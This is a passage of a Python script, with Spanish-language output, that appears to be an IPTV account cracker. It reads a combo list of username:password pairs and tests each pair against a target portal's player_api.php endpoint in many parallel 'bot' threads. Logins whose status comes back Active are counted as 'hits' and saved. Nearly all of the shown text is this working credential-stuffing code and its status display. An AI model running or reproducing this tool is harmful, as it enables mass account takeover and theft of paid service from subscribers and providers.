             ▂▄▄▓▄▄▂
          ◢◤ █▀▀████▄▄▄▄__◢◤
          █▄▂█ █▄███▀▀▀▀▀▀▀╬
          ◥█████◤
          ══╩══╩══
             ╬═╬          
             ╬═╬☻/
             ╬═╬/▌
             ╬═╬//                                                                                                                                                           \033[0m		 		 
\033[1;32m┌───────────────────────────\033[0m
\033[1;32m│\033[0m \033[1;33mServidor:\033[1;32m {portal}\033[0m
\033[1;32m│\033[0m \033[1;33mUser-Pass:
\033[1;32m│\033[0m \033[1;36m{user}:{pas}\033[0m
\033[1;32m│\033[0m \033[1;33mTotal: {combosay}/{combouz} 
\033[1;32m│\033[0m \033[1;33mCPM:\033[1;31m {cpm}\033[0m
\033[1;32m│\033[0m \033[1;33mInicio de escaneo: {current_time}
\033[1;32m│\033[0m Hits:\033[1;32m {hit} 
\033[1;32m│\033[0m \033[1;32mPorcentaje\033[1;33m {oran}%\033[0m
\033[1;32m└───────────────────────────\033[0m
\033[1;35m{text}\033[0m	
\033[1;32m┌───────────────────────────\033[0m	
\033[1;32m│\033[0m \033[1;32mNombre \033[1;36m{nick}\033[0m
\033[1;32m│\033[0m \033[1;33m\033[1;32m{num_bots}\033[1;33m Bots\033[0m
\033[1;32m│\033[0m \033[1;33mProtocolo:\033[1;31mHTTP|\033[1;32m{status_code}|\033[0m
\033[1;32m│\033[0m \033[1;33mAgent:\033[1;31m{authorX}{authorc}\033[0m
\033[1;32m│\033[0m \033[1;33mAtaque:\033[1;31m {atackX}\033[0m
\033[1;32m│\033[0m \033[1;33mCloudFlare:\033[1;31m {agentx}\033[0m
\033[1;32m│\033[0m \033[1;33mCombo:\033[1;31m {combouz}\033[0m
\033[1;32m└───────────────────────────\033[0m
	""")
	print(echo)
	cpm=time.time()
	if status_code==200:color="\33[1m\33[32m"
	if status_code==301:color="\33[1m\33[1;31m"
	if status_code==302:color="\33[1m\33[1;31m"
	if status_code==403:color="\33[1m\33[1;31m"
	if status_code==404:color="\33[1m\33[38;5;202m"
	if status_code==407:color="\33[1m\33[38;5;003m"
	if status_code==429:color="\33[1m\33[1m\33[93m"
	if status_code==500:color="\33[1m\33[38;5;202m"
	if status_code==503:color="\33[1m\33[38;5;226m"
	if status_code==512:color="\33[1m\33[38;5;134m"
	if status_code==520:color="\33[1m\33[35m"

combosay=0
def combogetir():
	combogeti=""
	global combosay
	combosay=combosay+1
	try:
		combogeti=(combototLen[combosay])
	except:pass
	return combogeti

bot=0
oran=""
def d1():
	global hit, hitr, bot
	bot=bot+1
	for paranormal in range(combouz):
		up=combogetir()
		if up:
			up = up.split(":")
			try:
				user=str(up[0].replace(" ",""))
			except:
				user=''
			try:
				pas=str(up[1].replace(" ",""))
				pas=str(pas.replace('\n',""))
			except:
				pas=''				
			oran = 0
			oran = round((combosay / combouz) * 100, 2)			

			link="http://"+portal+"/player_api.php?username="+user+"&password="+pas+"&type=m3u"
			veri=""
			while True:
				try:
					res = ses.get(link,headers=HEADERd, timeout=15, verify=False)
					break
				except:
					time.sleep(1)
			echox(user,pas,bot,combosay,oran,hit,res.status_code)		
			veri=str(res.text)
			if 'username' in veri:
			     status = veri.split('status":')[1]
			     status = status.split(',')[0]
			     status = status.replace('"', '')
			     if status == 'Active':
			     	print('\033[32mTienes un \033[31mHIT PERRO 👍 \n')
			     	hitr = f''
			     	hit=hit+1
			     	onay(veri,user,pas)

import threading
for xd in range(int(num_bots)):
	XP = threading.Thread(target=d1)
	XP.start()